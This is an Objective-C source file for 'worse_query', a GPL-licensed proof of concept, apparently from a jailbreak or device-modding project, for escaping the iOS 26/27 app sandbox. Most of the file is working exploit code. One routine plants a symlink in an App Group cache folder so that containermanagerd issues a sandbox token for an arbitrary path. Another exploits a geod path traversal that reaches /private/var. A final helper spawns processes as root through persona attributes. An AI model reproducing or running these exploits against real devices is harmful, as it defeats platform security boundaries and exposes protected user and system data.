/*
     worse_query - A sandbox escape PoC for iOS 26 and 27, again.
     Copyright (C) 2026 Taj C (forcequit)
     Modified for Regitela by ichitaso, 2026.

     This program is free software: you can redistribute it and/or modify
     it under the terms of the GNU General Public License as published by
     the Free Software Foundation, either version 3 of the License, or
     (at your option) any later version.

     This program is distributed in the hope that it will be useful,
     but WITHOUT ANY WARRANTY; without even the implied warranty of
     MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
     GNU General Public License for more details.

     You should have received a copy of the GNU General Public License
     along with this program.  If not, see <https://www.gnu.org/licenses/>.
*/

#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <xpc/xpc.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <fcntl.h>
#include <errno.h>
#include <spawn.h>
#include <string.h>
#include "SandboxEscape.h"

typedef void *(*container_query_create_fn)(void);
typedef void (*container_query_set_class_fn)(void *, uint64_t);
typedef void (*container_query_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*container_query_set_flags_fn)(void *, uint64_t);
typedef void (*container_query_set_part_fn)(void *, uint64_t);
typedef void (*container_query_set_part_domain_fn)(void *, const char *);
typedef void *(*container_query_get_single_result_fn)(void *);
typedef void (*container_query_free_fn)(void *);
typedef void *(*container_object_copy_fn)(void *);
typedef void (*container_object_free_fn)(void *);
typedef bool (*container_object_activate_fn)(void *, bool);
typedef const char *(*container_object_get_path_fn)(void *);
typedef char *(*container_copy_sandbox_token_fn)(void *);
typedef int64_t (*sandbox_extension_consume_fn)(const char *);
typedef int (*sandbox_extension_release_fn)(int64_t);
typedef void *(*sec_task_create_from_self_fn)(CFAllocatorRef);
typedef CFTypeRef (*sec_task_copy_value_for_entitlement_fn)(void *, CFStringRef, CFErrorRef *);

static void clean_symlink(NSString *group) {
    if (group != NULL) {
        NSFileManager *files = [NSFileManager defaultManager];
        NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
        if (groupRoot) {
            NSURL *caches = [groupRoot URLByAppendingPathComponent: @"Library/Caches"];
            [files removeItemAtURL: caches error: nil];
            [files createDirectoryAtURL: caches withIntermediateDirectories: false attributes: nil error: nil];
        }
    }
    return;
}

static char last_extension_class[128];

NSString *worse_query_last_extension_class(void) {
    return last_extension_class[0] ? [NSString stringWithUTF8String: last_extension_class] : nil;
}

static void remember_extension_class(const char *token) {
    last_extension_class[0] = 0;
    for (NSString *field in [[NSString stringWithUTF8String: token] componentsSeparatedByString: @";"]) {
        if ([field hasPrefix: @"com.apple."]) {
            strlcpy(last_extension_class, field.UTF8String, sizeof(last_extension_class));
            break;
        }
    }
}

int64_t worse_query(NSString *target, NSString *group, bool alt_flags, bool create_dir) {
    if (!create_dir) {
        struct stat st;
        if (lstat(target.fileSystemRepresentation, &st) != 0) return -255;
    }
    
    NSFileManager *files = [NSFileManager defaultManager];
    NSURL *groupRoot = [files containerURLForSecurityApplicationGroupIdentifier: group];
    if (!groupRoot) return -1;
    NSString *caches = [[groupRoot URLByAppendingPathComponent: @"Library/Caches"] path];
    
    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2;
    
    container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
    container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
    container_query_set_identifiers_fn query_set_group_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
    container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
    container_copy_sandbox_token_fn copy_sandbox_token = (container_copy_sandbox_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    sandbox_extension_consume_fn consume_extension = (sandbox_extension_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    if (!query_create || !query_set_class || !query_set_group_identifiers || !query_set_flags || !query_set_part || !query_get_single_result || !query_free || !copy_sandbox_token || !consume_extension) {
        dlclose(mgr);
        return -2;
    }
    
    void *query = query_create();
    if (!query) {
        dlclose(mgr);
        return -3;
    }
    
    xpc_object_t identifier;
    query_set_class(query, 7); // We're only using class 7 here (appGroup), which goes to containermanagerd
    identifier = xpc_string_create(group.UTF8String);
    query_set_group_identifiers(query, identifier);
    query_set_part(query, 3); // The query's part sets our base path, part 3 is Library/Caches
    if (alt_flags) {
        query_set_flags(query, 0x0000000800000000ULL); // Accessing App Group containers on iOS 26.x needs different flags, for whatever reason
    } else {
        query_set_flags(query, 0x0000008000000000ULL);
    }
    
    [files removeItemAtPath: caches error: nil];
    if ([files createSymbolicLinkAtPath: caches withDestinationPath: target error: nil] == false) {
        dlclose(mgr);
        return -4;
    }
    
    void *result = query_get_single_result(query);
    if (!result) {
        query_free(query);
        dlclose(mgr);
        clean_symlink(group);
        return -5;
    }
    char *token = copy_sandbox_token(result);
    if (!token) {
        query_free(query);
        dlclose(mgr);
        clean_symlink(group);
        return -6;
    }
    
    remember_extension_class(token);
    int64_t handle = consume_extension(token);
    query_free(query);
    free(token);
    dlclose(mgr);
    clean_symlink(group);
    
    return handle;
}

// No detachable token on iOS 26: the container object holds the live extension
// (freeing it revokes access), so keep each in a table keyed by a tagged handle.
#define GEOD_HANDLE_BASE 0x4000000000LL
#define GEOD_SLOTS 32
static void *geod_objects[GEOD_SLOTS];
static container_object_free_fn geod_free_fn;
static char geod_last_path_buf[1024];

NSString *geod_last_path(void) {
    return geod_last_path_buf[0] ? [NSString stringWithUTF8String: geod_last_path_buf] : nil;
}

static int geod_store(void *object, container_object_free_fn freeFn) {
    geod_free_fn = freeFn;
    for (int i = 0; i < GEOD_SLOTS; i++) {
        if (geod_objects[i] == NULL) {
            geod_objects[i] = object;
            return i;
        }
    }
    return -1;
}

void geod_release(int64_t handle) {
    int slot = (int)(handle - GEOD_HANDLE_BASE);
    if (slot < 0 || slot >= GEOD_SLOTS) return;
    void *object = geod_objects[slot];
    geod_objects[slot] = NULL;
    if (object && geod_free_fn) geod_free_fn(object);
}

// geod class-12 partDomain traversal (Geod-MCM-PoC by 0xjohnny): the base is
// com.apple.geod/Library/Caches, so six "../" reach /private/var, then descend.
int64_t geod_query(NSString *target) {
    struct stat st;
    if (lstat(target.fileSystemRepresentation, &st) != 0) return -255;

    NSString *relative = nil;
    for (NSString *prefix in @[@"/private/var/", @"/var/"]) {
        if ([target hasPrefix: prefix]) { relative = [target substringFromIndex: prefix.length]; break; }
    }
    if (!relative) return -255;
    NSString *part = [@"../../../../../../" stringByAppendingString: relative];

    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) return -2;

    container_query_create_fn query_create = (container_query_create_fn)dlsym(mgr, "container_query_create");
    container_query_set_class_fn query_set_class = (container_query_set_class_fn)dlsym(mgr, "container_query_set_class");
    container_query_set_identifiers_fn query_set_identifiers = (container_query_set_identifiers_fn)dlsym(mgr, "container_query_set_identifiers");
    container_query_set_flags_fn query_set_flags = (container_query_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    container_query_set_part_fn query_set_part = (container_query_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    container_query_set_part_domain_fn query_set_part_domain = (container_query_set_part_domain_fn)dlsym(mgr, "container_query_operation_set_part_domain");
    container_query_get_single_result_fn query_get_single_result = (container_query_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    container_query_free_fn query_free = (container_query_free_fn)dlsym(mgr, "container_query_free");
    container_object_copy_fn object_copy = (container_object_copy_fn)dlsym(mgr, "container_object_copy");
    container_object_free_fn object_free = (container_object_free_fn)dlsym(mgr, "container_object_free");
    container_object_activate_fn object_activate = (container_object_activate_fn)dlsym(mgr, "container_object_sandbox_extension_activate");
    container_object_get_path_fn object_get_path = (container_object_get_path_fn)dlsym(mgr, "container_object_get_path");
    if (!query_create || !query_set_class || !query_set_identifiers || !query_set_flags || !query_set_part || !query_set_part_domain || !query_get_single_result || !query_free || !object_copy || !object_free || !object_activate) {
        dlclose(mgr);
        return -2;
    }

    void *query = query_create();
    if (!query) {
        dlclose(mgr);
        return -3;
    }

    query_set_class(query, 12); // system-data container
    xpc_object_t identifier = xpc_string_create("com.apple.geod");
    query_set_identifiers(query, identifier);
    query_set_flags(query, 0x0000008100000000ULL);
    query_set_part(query, 3); // Library/Caches
    query_set_part_domain(query, part.fileSystemRepresentation);

    void *borrowed = query_get_single_result(query);
    void *object = borrowed ? object_copy(borrowed) : NULL;
    query_free(query);
    if (!object) {
        return -5;
    }
    const char *resolved = object_get_path ? object_get_path(object) : NULL;
    geod_last_path_buf[0] = 0;
    if (resolved) strlcpy(geod_last_path_buf, resolved, sizeof(geod_last_path_buf));
    if (!object_activate(object, false)) {
        object_free(object);
        return -6;
    }

    int slot = geod_store(object, object_free);
    if (slot < 0) {
        object_free(object);
        return -7;
    }
    return GEOD_HANDLE_BASE + slot;
}

NSString *worse_query_group(void) {
    NSMutableArray<NSString *> *groups = [NSMutableArray array];

    void *security = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_NOW | RTLD_LOCAL);
    if (security) {
        sec_task_create_from_self_fn task_create = (sec_task_create_from_self_fn)dlsym(security, "SecTaskCreateFromSelf");
        sec_task_copy_value_for_entitlement_fn copy_value = (sec_task_copy_value_for_entitlement_fn)dlsym(security, "SecTaskCopyValueForEntitlement");
        if (task_create && copy_value) {
            void *task = task_create(kCFAllocatorDefault);
            if (task) {
                CFTypeRef value = copy_value(task, CFSTR("com.apple.security.application-groups"), NULL);
                if (value) {
                    if (CFGetTypeID(value) == CFArrayGetTypeID()) {
                        for (id group in (__bridge NSArray *)value) {
                            if ([group isKindOfClass: [NSString class]]) [groups addObject: group];
                        }
                    }
                    CFRelease(value);
                }
                CFRelease(task);
            }
        }
    }
    [groups addObject: @"group.com.trollstorex.delayedota"];

    NSFileManager *files = [NSFileManager defaultManager];
    for (NSString *group in groups) {
        if ([files containerURLForSecurityApplicationGroupIdentifier: group]) return group;
    }
    return nil;
}

void worse_query_release(int64_t handle) {
    if (handle < 0) return;
    sandbox_extension_release_fn release_extension = (sandbox_extension_release_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (release_extension) release_extension(handle);
}

#pragma mark - root spawn

// Same trick as TrollStore's spawnRoot (Shared/TSUtil.m): posix_spawn with the
// persona spawn attributes makes the child start as uid 0 / gid 0. Needs
// `com.apple.private.persona-mgmt` in the signing entitlements.
#define RGT_PERSONA_FLAGS_OVERRIDE 1

// Resolved with dlsym so the build does not depend on private SDK headers.
typedef int (*rgt_persona_np_fn)(posix_spawnattr_t *, uid_t, uint32_t);
typedef int (*rgt_persona_id_fn)(posix_spawnattr_t *, uid_t);

static rgt_persona_np_fn rgt_persona_np(void) {
    static rgt_persona_np_fn fn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ fn = (rgt_persona_np_fn)dlsym(RTLD_DEFAULT, "posix_spawnattr_set_persona_np"); });
    return fn;
}

static rgt_persona_id_fn rgt_persona_uid(void) {
    static rgt_persona_id_fn fn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ fn = (rgt_persona_id_fn)dlsym(RTLD_DEFAULT, "posix_spawnattr_set_persona_uid_np"); });
    return fn;
}

static rgt_persona_id_fn rgt_persona_gid(void) {
    static rgt_persona_id_fn fn;
    static dispatch_once_t once;
    dispatch_once(&once, ^{ fn = (rgt_persona_id_fn)dlsym(RTLD_DEFAULT, "posix_spawnattr_set_persona_gid_np"); });
    return fn;
}

static NSString *rgt_read_all(NSString *path) {
    NSData *data = [NSData dataWithContentsOfFile:path];
    if (!data.length) return @"";
    NSString *text = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];
    if (text) return text;
    return [[NSString alloc] initWithData:data encoding:NSISOLatin1StringEncoding] ?: @"";
}

NSDictionary<NSString *, id> *rgt_spawn_root(NSString *path, NSArray<NSString *> *args) {
    if (!path.length) {
        return @{ @"spawnError": @(EINVAL), @"status": @(-1), @"stdout": @"", @"stderr": @"invalid path" };
    }

    NSMutableArray<NSString *> *argvList = [NSMutableArray arrayWithObject:path];
    if (args.count) [argvList addObjectsFromArray:args];
    NSUInteger argCount = argvList.count;
    char **argv = (char **)calloc(argCount + 1, sizeof(char *));
    if (!argv) {
        return @{ @"spawnError": @(ENOMEM), @"status": @(-1), @"stdout": @"", @"stderr": @"out of memory" };
    }
    for (NSUInteger i = 0; i < argCount; i++) {
        argv[i] = strdup(argvList[i].UTF8String);
    }
    argv[argCount] = NULL;

    NSString *stamp = [NSTemporaryDirectory() stringByAppendingPathComponent:
                       [NSString stringWithFormat:@"rgt-root-%@", NSUUID.UUID.UUIDString]];
    NSString *outPath = [stamp stringByAppendingString:@".out"];
    NSString *errPath = [stamp stringByAppendingString:@".err"];
    const char *outFS = outPath.fileSystemRepresentation;
    const char *errFS = errPath.fileSystemRepresentation;
    int outFd = open(outFS, O_CREAT | O_WRONLY | O_TRUNC, 0600);
    int errFd = open(errFS, O_CREAT | O_WRONLY | O_TRUNC, 0600);
    int devNull = open("/dev/null", O_RDONLY);

    NSDictionary<NSString *, id> *result = nil;
    if (outFd < 0 || errFd < 0) {
        int code = errno;
        result = @{ @"spawnError": @(code), @"status": @(-1), @"stdout": @"",
                    @"stderr": [NSString stringWithFormat:@"cannot create capture files: %s", strerror(code)] };
    } else {
        posix_spawn_file_actions_t actions;
        posix_spawn_file_actions_init(&actions);
        if (devNull >= 0) posix_spawn_file_actions_adddup2(&actions, devNull, STDIN_FILENO);
        posix_spawn_file_actions_adddup2(&actions, outFd, STDOUT_FILENO);
        posix_spawn_file_actions_adddup2(&actions, errFd, STDERR_FILENO);
        posix_spawn_file_actions_addclose(&actions, outFd);
        posix_spawn_file_actions_addclose(&actions, errFd);

        posix_spawnattr_t attr;
        posix_spawnattr_init(&attr);
        BOOL personaApplied = NO;
        if (rgt_persona_np() && rgt_persona_uid() && rgt_persona_gid()) {
            rgt_persona_np()(&attr, 99, RGT_PERSONA_FLAGS_OVERRIDE);
            rgt_persona_uid()(&attr, 0);
            rgt_persona_gid()(&attr, 0);
            personaApplied = YES;
        }

        pid_t pid = 0;
        int spawnError = posix_spawn(&pid, path.fileSystemRepresentation, &actions, &attr, argv, NULL);
        posix_spawnattr_destroy(&attr);
        posix_spawn_file_actions_destroy(&actions);

        if (spawnError != 0) {
            result = @{ @"spawnError": @(spawnError), @"status": @(-1), @"stdout": @"",
                        @"stderr": [NSString stringWithFormat:@"posix_spawn(%@) failed: %s (%d)",
                                    path, strerror(spawnError), spawnError] };
        } else {
            int waitStatus = 0;
            while (waitpid(pid, &waitStatus, 0) < 0) {
                if (errno == EINTR) continue;
                break;
            }
            int status = WIFEXITED(waitStatus) ? WEXITSTATUS(waitStatus)
                       : (WIFSIGNALED(waitStatus) ? (128 + WTERMSIG(waitStatus)) : -1);
            NSString *errText = rgt_read_all(errPath);
            if (!personaApplied) {
                errText = [errText stringByAppendingString:
                           @"\n[persona spawn attributes unavailable - child ran without root persona]"];
            }
            result = @{ @"spawnError": @0, @"status": @(status),
                        @"stdout": rgt_read_all(outPath), @"stderr": errText };
        }
    }

    if (outFd >= 0) close(outFd);
    if (errFd >= 0) close(errFd);
    if (devNull >= 0) close(devNull);
    for (NSUInteger i = 0; i < argCount; i++) free(argv[i]);
    free(argv);
    [[NSFileManager defaultManager] removeItemAtPath:outPath error:nil];
    [[NSFileManager defaultManager] removeItemAtPath:errPath error:nil];
    return result;
}
